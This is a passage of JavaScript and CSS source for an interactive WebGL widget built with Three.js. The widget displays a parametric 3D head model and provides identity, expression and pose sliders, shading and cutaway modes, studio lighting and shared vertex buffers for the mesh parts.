  --s5-text: var(--text-primary, #111827);
  --s5-text-muted: var(--text-secondary, #4b5563);
  --s5-text-faint: var(--text-muted, #6b7280);
  --s5-accent: var(--accent, #2478d0);
  --s5-accent-soft: var(--accent-soft, rgba(36, 120, 208, 0.11));
  --s5-accent-text: #ffffff;
  --s5-shadow: 0 10px 30px rgba(15, 23, 42, 0.08);
  --s5-radius: 14px;
  --s5-viewport-bg: radial-gradient(circle at 50% 42%, #f6f9fe 0%, #e4ecf6 100%);
  --s5-hud-bg: rgba(255, 255, 255, 0.86);
  --s5-hud-border: rgba(15, 23, 42, 0.1);
  --s5-track: #d5dfec;
  --s5-font: var(--font-sans, "Inter", -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif);
  --s5-mono: var(--font-mono, ui-monospace, "SFMono-Regular", Menlo, Consolas, monospace);

  font-family: var(--s5-font);
  color: var(--s5-text);
  background: var(--s5-bg);
  border: 1px solid var(--s5-border);
  border-radius: var(--s5-radius);
  box-shadow: var(--s5-shadow);
  overflow: hidden;
  display: grid;
  grid-template-columns: minmax(0, 1.38fr) minmax(320px, 0.92fr);
  min-height: 640px;
}

@media (max-width: 960px) {
  .gnm-s5-root {
    grid-template-columns: 1fr;
    min-height: auto;
  }
  .gnm-s5-viewport-col {
    min-height: 480px;
  }
  .gnm-s5-panel-col {
    border-left: none !important;
    border-top: 1px solid var(--s5-border);
    max-height: 540px;
  }
}

.gnm-s5-viewport-col {
  position: relative;
  display: flex;
  flex-direction: column;
  background: var(--s5-viewport-bg);
  min-height: 640px;
  user-select: none;
}

.gnm-s5-canvas-wrap {
  position: relative;
  flex: 1 1 auto;
  width: 100%;
  min-height: 460px;
  cursor: grab;
  overflow: hidden;
}

.gnm-s5-canvas-wrap:active {
  cursor: grabbing;
}

.gnm-s5-canvas-wrap canvas {
  display: block;
  width: 100% !important;
  height: 100% !important;
  outline: none;
}

.gnm-s5-vbar-top {
  position: absolute;
  top: 12px;
  left: 12px;
  right: 12px;
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  justify-content: space-between;
  gap: 8px;
  pointer-events: none;
  z-index: 5;
}

.gnm-s5-vbar-group {
  display: inline-flex;
  align-items: center;
  gap: 2px;
  padding: 3px;
  background: var(--s5-hud-bg);
  border: 1px solid var(--s5-hud-border);
  border-radius: 9px;
  backdrop-filter: blur(10px);
  -webkit-backdrop-filter: blur(10px);
  pointer-events: auto;
}

.gnm-s5-vbar-icon {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  width: 24px;
  height: 24px;
  color: var(--s5-text-faint);
  flex-shrink: 0;
  cursor: default;
}

.gnm-s5-vbar-icon svg {
  width: 15px;
  height: 15px;
  display: block;
}

.gnm-s5-pill {
  appearance: none;
  border: 1px solid transparent;
  background: transparent;
  color: var(--s5-text-muted);
  font-family: var(--s5-font);
  font-size: 11.5px;
  font-weight: 500;
  padding: 4px 8px;
  border-radius: 6px;
  cursor: pointer;
  transition: background 0.14s ease, color 0.14s ease, border-color 0.14s ease;
  white-space: nowrap;
}

.gnm-s5-pill:hover {
  color: var(--s5-text);
  background: var(--s5-accent-soft);
}

.gnm-s5-pill.is-active {
  background: var(--s5-accent);
  color: var(--s5-accent-text);
  font-weight: 600;
}

.gnm-s5-vbar-bottom-left {
  position: absolute;
  bottom: 12px;
  left: 12px;
  display: inline-flex;
  align-items: center;
  gap: 3px;
  padding: 4px;
  background: var(--s5-hud-bg);
  border: 1px solid var(--s5-hud-border);
  border-radius: 10px;
  box-shadow: 0 4px 14px rgba(15, 23, 42, 0.08);
  backdrop-filter: blur(10px);
  -webkit-backdrop-filter: blur(10px);
  z-index: 5;
}

.gnm-s5-vbar-bottom-left .gnm-s5-pill {
  color: var(--s5-text);
}

.gnm-s5-vbar-bottom-left .gnm-s5-pill:hover {
  color: var(--s5-accent);
  background: var(--s5-accent-soft);
}

.gnm-s5-vbar-divider {
  width: 1px;
  height: 16px;
  background: var(--s5-border);
  margin: 0 1px;
}

.gnm-s5-panel-col {
  display: flex;
  flex-direction: column;
  background: var(--s5-bg);
  border-left: 1px solid var(--s5-border);
  max-height: 680px;
}

.gnm-s5-tabs {
  display: grid;
  grid-template-columns: repeat(3, 1fr);
  gap: 4px;
  padding: 10px 12px 8px;
  background: var(--s5-bg-muted);
  border-bottom: 1px solid var(--s5-border);
}

.gnm-s5-tab {
  appearance: none;
  border: 1px solid transparent;
  background: transparent;
  color: var(--s5-text-muted);
  font-family: var(--s5-font);
  font-size: 13px;
  font-weight: 600;
  padding: 8px 6px;
  border-radius: 8px;
  cursor: pointer;
  display: inline-flex;
  align-items: center;
  justify-content: center;
  gap: 6px;
  transition: background 0.14s ease, color 0.14s ease, border-color 0.14s ease;
}

.gnm-s5-tab:hover {
  color: var(--s5-text);
  background: var(--s5-accent-soft);
}

.gnm-s5-tab.is-active {
  background: var(--s5-bg-elev);
  color: var(--s5-accent);
  border-color: var(--s5-border);
  box-shadow: 0 2px 6px rgba(15, 23, 42, 0.06);
}

.gnm-s5-tab-count {
  font-size: 10.5px;
  font-family: var(--s5-mono);
  padding: 1px 5px;
  border-radius: 99px;
  background: var(--s5-accent-soft);
  color: var(--s5-accent);
}

.gnm-s5-panel-body {
  flex: 1 1 auto;
  overflow-y: auto;
  padding: 12px 14px 16px;
}

.gnm-s5-pane {
  display: none;
}

.gnm-s5-pane.is-active {
  display: block;
}

.gnm-s5-pane-head {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 8px;
  margin-bottom: 10px;
}

.gnm-s5-pane-desc {
  font-size: 12px;
  color: var(--s5-text-faint);
  line-height: 1.35;
}

.gnm-s5-btn-sm {
  appearance: none;
  border: 1px solid var(--s5-border);
  background: var(--s5-bg-muted);
  color: var(--s5-text-muted);
  font-family: var(--s5-font);
  font-size: 11.5px;
  font-weight: 500;
  padding: 4px 9px;
  border-radius: 7px;
  cursor: pointer;
  white-space: nowrap;
  transition: border-color 0.14s ease, color 0.14s ease;
}

.gnm-s5-btn-sm:hover {
  border-color: var(--s5-accent);
  color: var(--s5-accent);
}

.gnm-s5-group {
  background: var(--s5-bg-muted);
  border: 1px solid var(--s5-border);
  border-radius: 10px;
  padding: 10px 12px 8px;
  margin-bottom: 10px;
}

.gnm-s5-group-head {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 8px;
  margin-bottom: 8px;
}

.gnm-s5-group-title {
  font-size: 12px;
  font-weight: 700;
  letter-spacing: 0.01em;
  color: var(--s5-text);
  display: inline-flex;
  align-items: center;
  gap: 6px;
}

.gnm-s5-badge {
  font-size: 10px;
  font-weight: 600;
  font-family: var(--s5-mono);
  padding: 1px 6px;
  border-radius: 99px;
  background: var(--s5-bg);
  border: 1px solid var(--s5-border);
  color: var(--s5-text-faint);
}

.gnm-s5-check {
  display: inline-flex;
  align-items: center;
  gap: 5px;
  font-size: 11.5px;
  font-weight: 500;
  color: var(--s5-text-muted);
  cursor: pointer;
  user-select: none;
}

.gnm-s5-check input {
  accent-color: var(--s5-accent);
  margin: 0;
  cursor: pointer;
}

.gnm-s5-row {
  display: grid;
  grid-template-columns: minmax(118px, 1.08fr) minmax(88px, 1.22fr) 50px;
  align-items: center;
  gap: 8px;
  margin-bottom: 6px;
}

.gnm-s5-row:last-child {
  margin-bottom: 0;
}

.gnm-s5-row-label {
  font-size: 12px;
  color: var(--s5-text-muted);
  white-space: nowrap;
  overflow: hidden;
  text-overflow: ellipsis;
  cursor: pointer;
}

.gnm-s5-row-label:hover {
  color: var(--s5-text);
}

.gnm-s5-slider-wrap {
  position: relative;
  display: flex;
  align-items: center;
}

.gnm-s5-slider {
  -webkit-appearance: none;
  appearance: none;
  width: 100%;
  height: 5px;
  border-radius: 99px;
  background: var(--s5-track);
  outline: none;
  cursor: pointer;
}

.gnm-s5-slider::-webkit-slider-thumb {
  -webkit-appearance: none;
  appearance: none;
  width: 14px;
  height: 14px;
  border-radius: 50%;
  background: var(--s5-accent);
  border: 2px solid var(--s5-bg-elev);
  box-shadow: 0 1px 4px rgba(0, 0, 0, 0.25);
  transition: transform 0.1s ease;
}

.gnm-s5-slider::-webkit-slider-thumb:hover {
  transform: scale(1.14);
}

.gnm-s5-slider::-moz-range-thumb {
  width: 14px;
  height: 14px;
  border-radius: 50%;
  background: var(--s5-accent);
  border: 2px solid var(--s5-bg-elev);
  box-shadow: 0 1px 4px rgba(0, 0, 0, 0.25);
}

.gnm-s5-val {
  font-family: var(--s5-mono);
  font-size: 11.5px;
  text-align: right;
  color: var(--s5-text-faint);
  font-variant-numeric: tabular-nums;
}

.gnm-s5-val.is-nonzero {
  color: var(--s5-accent);
  font-weight: 600;
}

.gnm-s5-panel-foot {
  display: flex;
  align-items: center;
  justify-content: space-between;
  padding: 9px 14px;
  background: var(--s5-bg-muted);
  border-top: 1px solid var(--s5-border);
  font-size: 11.5px;
  color: var(--s5-text-faint);
}

.gnm-s5-loading {
  position: absolute;
  inset: 0;
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  gap: 8px;
  font-size: 13px;
  color: var(--s5-text-muted);
  background: var(--s5-viewport-bg);
  z-index: 10;
}
`;
    document.head.appendChild(style);
  }

  // ---------------------------------------------------------------------------
  // Color & Shared UV-Seam Buffer Helpers
  // ---------------------------------------------------------------------------
  function srgbToLinear(c) {
    return c <= 0.04045 ? c / 12.92 : Math.pow((c + 0.055) / 1.055, 2.4);
  }

  function buildRenderColors(unpacked) {
    const V = unpacked.numVertices;
    const R = unpacked.numUvVertices;
    const remap = unpacked.uvVertexRemap;
    const vcU8 = unpacked.vertexColorsU8;
    const colors = new Float32Array(R * 3);

    if (vcU8 && vcU8.length >= V * 3) {
      for (let i = 0; i < R; i++) {
        const mv = (remap ? remap[i] : i) * 3;
        const rv = i * 3;
        colors[rv] = srgbToLinear(vcU8[mv] / 255.0);
        colors[rv + 1] = srgbToLinear(vcU8[mv + 1] / 255.0);
        colors[rv + 2] = srgbToLinear(vcU8[mv + 2] / 255.0);
      }
      return colors;
    }

    const lr = srgbToLinear(50 / 255);
    const lg = srgbToLinear(156 / 255);
    const lb = srgbToLinear(237 / 255);
    for (let i = 0; i < R; i++) {
      colors[i * 3] = lr;
      colors[i * 3 + 1] = lg;
      colors[i * 3 + 2] = lb;
    }
    return colors;
  }

  function buildPartIndexBuffer(uvTriangles, triIdList) {
    const out = new Uint16Array(triIdList.length * 3);
    for (let i = 0; i < triIdList.length; i++) {
      const t3 = triIdList[i] * 3;
      const d3 = i * 3;
      out[d3] = uvTriangles[t3];
      out[d3 + 1] = uvTriangles[t3 + 1];
      out[d3 + 2] = uvTriangles[t3 + 2];
    }
    return out;
  }

  // ---------------------------------------------------------------------------
  // Main Widget Mount Function
  // ---------------------------------------------------------------------------
  function mount(container, options) {
    const opts = options || {};
    const THREE = opts.THREE || root.THREE;
    const rawData = opts.modelData || root.GNM_DATA;

    if (!container) throw new Error('GNMSec5Demo.mount: container element is required');
    if (!THREE) throw new Error('GNMSec5Demo.mount: THREE is not loaded');

    injectStyles();

    const rootEl = document.createElement('div');
    rootEl.className = 'gnm-s5-root';
    container.innerHTML = '';
    container.appendChild(rootEl);

    const vpCol = document.createElement('div');
    vpCol.className = 'gnm-s5-viewport-col';
    rootEl.appendChild(vpCol);

    const canvasWrap = document.createElement('div');
    canvasWrap.className = 'gnm-s5-canvas-wrap';
    vpCol.appendChild(canvasWrap);

    const loadingEl = document.createElement('div');
    loadingEl.className = 'gnm-s5-loading';
    loadingEl.textContent = rawData
      ? 'Initializing GNM WebGL model…'
      : 'Waiting for GNM model bundle…';
    canvasWrap.appendChild(loadingEl);

    if (!rawData) {
      return {
        dispose: () => { container.innerHTML = ''; },
      };
    }

    // Unpack and initialize pure-JS GNM solver
    const unpacked = unpackModelData(rawData);
    const solver = new GNMSolver(unpacked);

    // Parameter state
    const state = {
      identity: new Float32Array(solver.numIdentity),
      expression: new Float32Array(solver.numExpression),
      poseDeg: new Float32Array(10),
      rotations: new Float32Array(solver.numJoints * 3),
      translation: new Float32Array(3),
      mirrorEyes: false,
      coupleGaze: true,
      shadingMode: 'edgeflow', // 'edgeflow' | 'wireframe'
      internalMode: 'solid',   // 'solid' | 'xray' | 'cutaway'
    };

    // -------------------------------------------------------------------------
    // Viewport HUD Controls (Top Toolbar)
    // -------------------------------------------------------------------------
    const vbarTop = document.createElement('div');
    vbarTop.className = 'gnm-s5-vbar-top';
    vpCol.appendChild(vbarTop);

    const shadingGroup = document.createElement('div');
    shadingGroup.className = 'gnm-s5-vbar-group';
    shadingGroup.setAttribute('role', 'group');
    shadingGroup.setAttribute('aria-label', 'Shading');
    shadingGroup.title = 'Shading';
    shadingGroup.innerHTML = `<span class="gnm-s5-vbar-icon" role="img" title="Shading" aria-label="Shading"><svg viewBox="0 0 18 18" fill="none" stroke="currentColor" stroke-width="1.45" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="9" cy="9" r="6.75"/><ellipse cx="9" cy="9" rx="3.2" ry="6.75"/><path d="M2.5 9h13"/><path d="M3.6 5.6c1.5.75 3.35 1.15 5.4 1.15s3.9-.4 5.4-1.15"/><path d="M3.6 12.4c1.5-.75 3.35-1.15 5.4-1.15s3.9.4 5.4 1.15"/></svg></span>`;
    const shadingBtns = {};
    [
      ['edgeflow', 'Edgeflow'],
      ['wireframe', 'Wireframe'],
    ].forEach(([mode, text]) => {
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'gnm-s5-pill' + (mode === state.shadingMode ? ' is-active' : '');
      btn.textContent = text;
      btn.dataset.mode = mode;
      btn.addEventListener('click', () => setShadingMode(mode));
      shadingGroup.appendChild(btn);
      shadingBtns[mode] = btn;
    });
    vbarTop.appendChild(shadingGroup);

    const internalGroup = document.createElement('div');
    internalGroup.className = 'gnm-s5-vbar-group';
    internalGroup.setAttribute('role', 'group');
    internalGroup.setAttribute('aria-label', 'Internal Parts');
    internalGroup.title = 'Internal Parts';
    internalGroup.innerHTML = `<span class="gnm-s5-vbar-icon" role="img" title="Internal Parts" aria-label="Internal Parts"><svg viewBox="0 0 18 18" fill="none" stroke="currentColor" stroke-width="1.45" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><polygon points="9 2.3 15.75 5.85 9 9.45 2.3 5.85 9 2.3"/><polyline points="2.3 9.15 9 12.75 15.75 9.15"/><polyline points="2.3 12.45 9 16.05 15.75 12.45"/></svg></span>`;
    const internalBtns = {};
    [
      ['solid', 'Solid'],
      ['xray', 'X-Ray'],
      ['cutaway', 'Cutaway'],
    ].forEach(([mode, text]) => {
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'gnm-s5-pill' + (mode === state.internalMode ? ' is-active' : '');
      btn.textContent = text;
      btn.dataset.mode = mode;
      btn.addEventListener('click', () => setInternalMode(mode));
      internalGroup.appendChild(btn);
      internalBtns[mode] = btn;
    });
    vbarTop.appendChild(internalGroup);

    const vbarBottomLeft = document.createElement('div');
    vbarBottomLeft.className = 'gnm-s5-vbar-bottom-left';
    const resetViewBtn = document.createElement('button');
    resetViewBtn.type = 'button';
    resetViewBtn.className = 'gnm-s5-pill';
    resetViewBtn.dataset.action = 'reset-view';
    resetViewBtn.textContent = 'Reset View';
    resetViewBtn.addEventListener('click', () => resetView(true));
    const resetDivider = document.createElement('span');
    resetDivider.className = 'gnm-s5-vbar-divider';
    resetDivider.setAttribute('aria-hidden', 'true');
    const resetAllBtn = document.createElement('button');
    resetAllBtn.type = 'button';
    resetAllBtn.className = 'gnm-s5-pill';
    resetAllBtn.dataset.action = 'reset-all';
    resetAllBtn.textContent = 'Reset All';
    resetAllBtn.addEventListener('click', () => resetAll(true));
    vbarBottomLeft.appendChild(resetViewBtn);
    vbarBottomLeft.appendChild(resetDivider);
    vbarBottomLeft.appendChild(resetAllBtn);
    vpCol.appendChild(vbarBottomLeft);

    // -------------------------------------------------------------------------
    // Right Control Panel (Tabs: Identity, Expression, Pose)
    // -------------------------------------------------------------------------
    const panelCol = document.createElement('div');
    panelCol.className = 'gnm-s5-panel-col';
    rootEl.appendChild(panelCol);

    const tabsBar = document.createElement('div');
    tabsBar.className = 'gnm-s5-tabs';
    tabsBar.setAttribute('role', 'tablist');
    panelCol.appendChild(tabsBar);

    const panelBody = document.createElement('div');
    panelBody.className = 'gnm-s5-panel-body';
    panelCol.appendChild(panelBody);

    const panelFoot = document.createElement('div');
    panelFoot.className = 'gnm-s5-panel-foot';
    panelFoot.innerHTML = `<span>Double-click any slider to reset to zero</span>`;
    panelCol.appendChild(panelFoot);

    const sliderRefs = {
      identity: new Array(solver.numIdentity),
      expression: new Array(solver.numExpression),
      pose: new Array(10),
    };

    const tabDefs = [
      { id: 'identity', label: 'Identity', count: '10', desc: 'Composite linear shape basis (β, in σ units).' },
      { id: 'expression', label: 'Expression', count: '21', desc: 'Localized face, tongue, and pupil blendshapes (φ).' },
      { id: 'pose', label: 'Pose', count: '10', desc: 'Articulated LBS joint rotations (axis-angle).' },
    ];

    const tabButtons = {};
    const tabPanes = {};

    function activateTab(tabId) {
      Object.keys(tabButtons).forEach((id) => {
        const active = id === tabId;
        tabButtons[id].classList.toggle('is-active', active);
        tabButtons[id].setAttribute('aria-selected', active ? 'true' : 'false');
        tabPanes[id].classList.toggle('is-active', active);
      });
    }

    function formatValue(val, unit) {
      if (unit === '°') {
        const sign = val > 0.05 ? '+' : '';
        return sign + val.toFixed(1) + '°';
      }
      const sign = val > 0.005 ? '+' : '';
      return sign + val.toFixed(2);
    }

    function updateSliderDOM(category, idx, val, unit) {
      const ref = sliderRefs[category][idx];
      if (!ref) return;
      ref.input.value = String(val);
      ref.valEl.textContent = formatValue(val, unit);
      ref.valEl.classList.toggle('is-nonzero', Math.abs(val) > 1e-4);
    }

    function buildGroupCard(group, category) {
      const card = document.createElement('div');
      card.className = 'gnm-s5-group';

      const head = document.createElement('div');
      head.className = 'gnm-s5-group-head';
      head.innerHTML = `<span class="gnm-s5-group-title">${group.title} <span class="gnm-s5-badge">${group.badge}</span></span>`;

      if (group.hasMirrorToggle) {
        const chk = document.createElement('label');
        chk.className = 'gnm-s5-check';
        chk.innerHTML = `<input type="checkbox" /> <span>Mirror Eyes</span>`;
        const inp = chk.querySelector('input');
        inp.checked = state.mirrorEyes;
        inp.addEventListener('change', () => {
          state.mirrorEyes = inp.checked;
          if (state.mirrorEyes) {
            for (let k = 0; k < 5; k++) {
              state.expression[5 + k] = state.expression[k];
              updateSliderDOM('expression', 5 + k, state.expression[5 + k]);
            }
            markMeshDirty();
          }
        });
        head.appendChild(chk);
      }

      if (group.hasCoupleToggle) {
        const chk = document.createElement('label');
        chk.className = 'gnm-s5-check';
        chk.innerHTML = `<input type="checkbox" /> <span>Couple Eye Gaze</span>`;
        const inp = chk.querySelector('input');
        inp.checked = state.coupleGaze;
        inp.addEventListener('change', () => {
          state.coupleGaze = inp.checked;
          if (state.coupleGaze) {
            state.poseDeg[8] = state.poseDeg[6];
            state.poseDeg[9] = state.poseDeg[7];
            updateSliderDOM('pose', 8, state.poseDeg[8], '°');
            updateSliderDOM('pose', 9, state.poseDeg[9], '°');
            syncPoseRotations();
            markMeshDirty();
          }
        });
        head.appendChild(chk);
      }

      card.appendChild(head);

      group.items.forEach((item) => {
        const row = document.createElement('div');
        row.className = 'gnm-s5-row';

        const lbl = document.createElement('label');
        lbl.className = 'gnm-s5-row-label';
        lbl.textContent = item.label;
        lbl.title = `${item.key} (double-click to reset)`;

        const wrap = document.createElement('div');
        wrap.className = 'gnm-s5-slider-wrap';

        const input = document.createElement('input');
        input.type = 'range';
        input.className = 'gnm-s5-slider';
        input.min = String(item.min);
        input.max = String(item.max);
        input.step = String(item.step);
        input.value = String(item.def);
        input.dataset.paramKey = item.key;

        const valEl = document.createElement('span');
        valEl.className = 'gnm-s5-val';
        valEl.textContent = formatValue(item.def, item.unit);

        const setSingleValue = (v) => {
          cancelAnim();
          if (category === 'identity') {
            state.identity[item.index] = v;
            updateSliderDOM('identity', item.index, v);
          } else if (category === 'expression') {
            state.expression[item.index] = v;
            updateSliderDOM('expression', item.index, v);
            if (state.mirrorEyes && item.mirrorPartner !== undefined) {
              state.expression[item.mirrorPartner] = v;
              updateSliderDOM('expression', item.mirrorPartner, v);
            }
          } else if (category === 'pose') {
            state.poseDeg[item.index] = v;
            updateSliderDOM('pose', item.index, v, '°');
            if (state.coupleGaze && item.couplePartner !== undefined) {
              state.poseDeg[item.couplePartner] = v;
              updateSliderDOM('pose', item.couplePartner, v, '°');
            }
            syncPoseRotations();
          }
          markMeshDirty();
        };

        input.addEventListener('input', () => setSingleValue(parseFloat(input.value)));
        input.addEventListener('dblclick', () => setSingleValue(item.def));
        lbl.addEventListener('dblclick', () => setSingleValue(item.def));

        wrap.appendChild(input);
        row.appendChild(lbl);
        row.appendChild(wrap);
        row.appendChild(valEl);
        card.appendChild(row);

        sliderRefs[category][item.index] = { input: input, valEl: valEl, item: item };
      });

      return card;
    }

    tabDefs.forEach((t, idx) => {
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'gnm-s5-tab' + (idx === 0 ? ' is-active' : '');
      btn.setAttribute('role', 'tab');
      btn.setAttribute('aria-selected', idx === 0 ? 'true' : 'false');
      btn.innerHTML = `${t.label} <span class="gnm-s5-tab-count">${t.count}</span>`;
      btn.addEventListener('click', () => activateTab(t.id));
      tabsBar.appendChild(btn);
      tabButtons[t.id] = btn;

      const pane = document.createElement('div');
      pane.className = 'gnm-s5-pane' + (idx === 0 ? ' is-active' : '');
      pane.setAttribute('role', 'tabpanel');

      const paneHead = document.createElement('div');
      paneHead.className = 'gnm-s5-pane-head';
      paneHead.innerHTML = `<span class="gnm-s5-pane-desc">${t.desc}</span>`;
      const resetTabBtn = document.createElement('button');
      resetTabBtn.type = 'button';
      resetTabBtn.className = 'gnm-s5-btn-sm';
      resetTabBtn.textContent = `Reset ${t.label}`;
      resetTabBtn.addEventListener('click', () => resetCategory(t.id, true));
      paneHead.appendChild(resetTabBtn);
      pane.appendChild(paneHead);

      const groups = t.id === 'identity' ? IDENTITY_GROUPS : (t.id === 'expression' ? EXPRESSION_GROUPS : POSE_GROUPS);
      groups.forEach((g) => pane.appendChild(buildGroupCard(g, t.id)));

      panelBody.appendChild(pane);
      tabPanes[t.id] = pane;
    });

    // -------------------------------------------------------------------------
    // Pose Degrees -> Axis-Angle Radians Synchronization
    // -------------------------------------------------------------------------
    function syncPoseRotations() {
      const d = state.poseDeg;
      const r = state.rotations;
      eulerYXZToAxisAngle(d[0] * DEG2RAD, d[1] * DEG2RAD, d[2] * DEG2RAD, r, 0); // neck
      eulerYXZToAxisAngle(d[3] * DEG2RAD, d[4] * DEG2RAD, d[5] * DEG2RAD, r, 3); // head
      eulerYXZToAxisAngle(d[6] * DEG2RAD, d[7] * DEG2RAD, 0, r, 6);              // left_eye
      eulerYXZToAxisAngle(d[8] * DEG2RAD, d[9] * DEG2RAD, 0, r, 9);              // right_eye
    }

    // -------------------------------------------------------------------------
    // Three.js Scene & Shared UV-Seam-Free Multi-Part Geometry
    // -------------------------------------------------------------------------
    const scene = new THREE.Scene();

    const width0 = canvasWrap.clientWidth || 680;
    const height0 = canvasWrap.clientHeight || 620;
    const camera = new THREE.PerspectiveCamera(30, width0 / height0, 0.02, 20.0);

    const centerArr = (rawData.coordinateConvention && rawData.coordinateConvention.templateCenter) || [0.0, 0.245, 0.032];
    const DEFAULT_TARGET = new THREE.Vector3(centerArr[0], centerArr[1] - 0.004, centerArr[2]);
    const DEFAULT_CAM_POS = new THREE.Vector3(centerArr[0] + 0.06, centerArr[1] + 0.015, centerArr[2] + 0.78);
    camera.position.copy(DEFAULT_CAM_POS);

    const renderer = new THREE.WebGLRenderer({
      antialias: true,
      alpha: true,
      powerPreference: 'high-performance',
    });
    renderer.setPixelRatio(Math.min(window.devicePixelRatio || 1, 2));
    renderer.setSize(width0, height0, false);
    if (THREE.sRGBEncoding !== undefined && 'outputEncoding' in renderer) {
      renderer.outputEncoding = THREE.sRGBEncoding;
    } else if (THREE.SRGBColorSpace !== undefined && 'outputColorSpace' in renderer) {
      renderer.outputColorSpace = THREE.SRGBColorSpace;
    }
    renderer.toneMapping = THREE.ACESFilmicToneMapping;
    renderer.toneMappingExposure = 1.05;
    canvasWrap.appendChild(renderer.domElement);

    const controls = new THREE.OrbitControls(camera, renderer.domElement);
    controls.target.copy(DEFAULT_TARGET);
    controls.enableDamping = true;
    controls.dampingFactor = 0.08;
    controls.rotateSpeed = 0.78;
    controls.zoomSpeed = 0.9;
    controls.panSpeed = 0.65;
    controls.minDistance = 0.22;
    controls.maxDistance = 1.7;
    controls.update();

    // Studio 3-point lighting
    const hemiLight = new THREE.HemisphereLight(0xf8fbff, 0xcbd5e1, 0.72);
    scene.add(hemiLight);

    const keyLight = new THREE.DirectionalLight(0xfffaf2, 1.05);
    keyLight.position.set(1.1, 1.5, 1.9);
    scene.add(keyLight);

    const fillLight = new THREE.DirectionalLight(0xdbeafe, 0.48);
    fillLight.position.set(-1.5, 0.4, 1.1);
    scene.add(fillLight);

    const rimLight = new THREE.DirectionalLight(0xe0f2fe, 0.52);
    rimLight.position.set(-0.6, 1.2, -1.6);
    scene.add(rimLight);

    // GNM edgeflow texture (Three.js default flipY = true matches unpacked.uvCoords)
    let edgeflowTexture = null;
    if (rawData.edgeflowTextureDataUrl) {
      const texLoader = new THREE.TextureLoader();
      edgeflowTexture = texLoader.load(rawData.edgeflowTextureDataUrl, () => {
        needsRender = true;
      });
      if (THREE.sRGBEncoding !== undefined && 'encoding' in edgeflowTexture) {
        edgeflowTexture.encoding = THREE.sRGBEncoding;
      }
      edgeflowTexture.anisotropy = Math.min(renderer.capabilities.getMaxAnisotropy(), 8);
      edgeflowTexture.flipY = true;
    }

    // Shared GPU vertex buffers (18,437 vertices = 17,821 base + 616 UV seam duplicates)
    const numBaseVerts = solver.numVertices;
    const numRenderVerts = unpacked.numUvVertices;
    const uvRemap = unpacked.uvVertexRemap;

    const renderPosArray = new Float32Array(numRenderVerts * 3);
    const renderNormArray = new Float32Array(numRenderVerts * 3);
    const renderColorArray = buildRenderColors(unpacked);

    const sharedPosAttr = new THREE.BufferAttribute(renderPosArray, 3);
    sharedPosAttr.setUsage(THREE.DynamicDrawUsage);
    const sharedNormAttr = new THREE.BufferAttribute(renderNormArray, 3);
    sharedNormAttr.setUsage(THREE.DynamicDrawUsage);
    const sharedColorAttr = new THREE.BufferAttribute(renderColorArray, 3);
    const sharedUvAttr = unpacked.uvCoords ? new THREE.BufferAttribute(unpacked.uvCoords, 2) : null;

    function syncSharedRenderBuffers(modelVerts, modelNormals) {
      // Base 17,821 vertices map 1:1 (single fast native memcpy!)
      renderPosArray.set(modelVerts);
      renderNormArray.set(modelNormals);
      // Only 616 UV-seam duplicate vertices to copy
      if (uvRemap && numRenderVerts > numBaseVerts) {
        for (let i = numBaseVerts; i < numRenderVerts; i++) {
          const mv = uvRemap[i] * 3;
          const rv = i * 3;
          renderPosArray[rv] = modelVerts[mv];
          renderPosArray[rv + 1] = modelVerts[mv + 1];
          renderPosArray[rv + 2] = modelVerts[mv + 2];
          renderNormArray[rv] = modelNormals[mv];
          renderNormArray[rv + 1] = modelNormals[mv + 1];
          renderNormArray[rv + 2] = modelNormals[mv + 2];
        }
      }
      sharedPosAttr.needsUpdate = true;
      sharedNormAttr.needsUpdate = true;
    }

    // Evaluate neutral bind pose once to populate GPU buffers
    const initVerts = solver.evaluate(state.identity, state.expression, state.rotations, state.translation);
    const initNormals = solver.computeVertexNormals();
    syncSharedRenderBuffers(initVerts, initNormals);

    // Materials (edgeflow texture on skin only; clean vertex colors on internal parts)
    const skinLeftMat = new THREE.MeshStandardMaterial({
      color: 0xffffff,
      vertexColors: true,
      map: edgeflowTexture,
      roughness: 0.54,
      metalness: 0.03,
      side: THREE.FrontSide,
    });
    const skinRightMat = new THREE.MeshStandardMaterial({
      color: 0xffffff,
      vertexColors: true,
      map: edgeflowTexture,
      roughness: 0.54,
      metalness: 0.03,
      side: THREE.FrontSide,
    });
    const teethMat = new THREE.MeshStandardMaterial({
      color: 0xffffff,
      vertexColors: true,
      map: null,
      roughness: 0.28,
      metalness: 0.04,
      side: THREE.DoubleSide,
    });
    const tongueMat = new THREE.MeshStandardMaterial({
      color: 0xffffff,
      vertexColors: true,
      map: null,
      roughness: 0.42,
      metalness: 0.02,
      side: THREE.DoubleSide,
    });
    const eyeballsMat = new THREE.MeshStandardMaterial({
      color: 0xffffff,
      vertexColors: true,
      map: null,
      roughness: 0.14,
      metalness: 0.08,
      side: THREE.FrontSide,
    });
    const wireMat = new THREE.MeshBasicMaterial({
      color: SCENE_CFG.wireColor,
      wireframe: true,
      transparent: true,
      opacity: SCENE_CFG.wireOpacity,
      depthTest: true,
    });

    const PART_MATERIALS = {
      skin_left: skinLeftMat,
      skin_right: skinRightMat,
      teeth: teethMat,
      tongue: tongueMat,
      eyeballs: eyeballsMat,
    };

    const headGroup = new THREE.Group();
    scene.add(headGroup);

    const partMeshes = {};
    const wireMeshes = {};

    ['skin_left', 'skin_right', 'teeth', 'tongue', 'eyeballs'].forEach((partKey) => {
      const triIds = unpacked.partTriangles[partKey];
      if (!triIds || triIds.length === 0) return;

      const geom = new THREE.BufferGeometry();
      geom.setAttribute('position', sharedPosAttr);
      geom.setAttribute('normal', sharedNormAttr);
      geom.setAttribute('color', sharedColorAttr);
      if (sharedUvAttr && (partKey === 'skin_left' || partKey === 'skin_right')) {
        geom.setAttribute('uv', sharedUvAttr);
      }
      const idxBuf = buildPartIndexBuffer(unpacked.uvTriangles, triIds);
      geom.setIndex(new THREE.BufferAttribute(idxBuf, 1));

      const mat = PART_MATERIALS[partKey];
      const mesh = new THREE.Mesh(geom, mat);
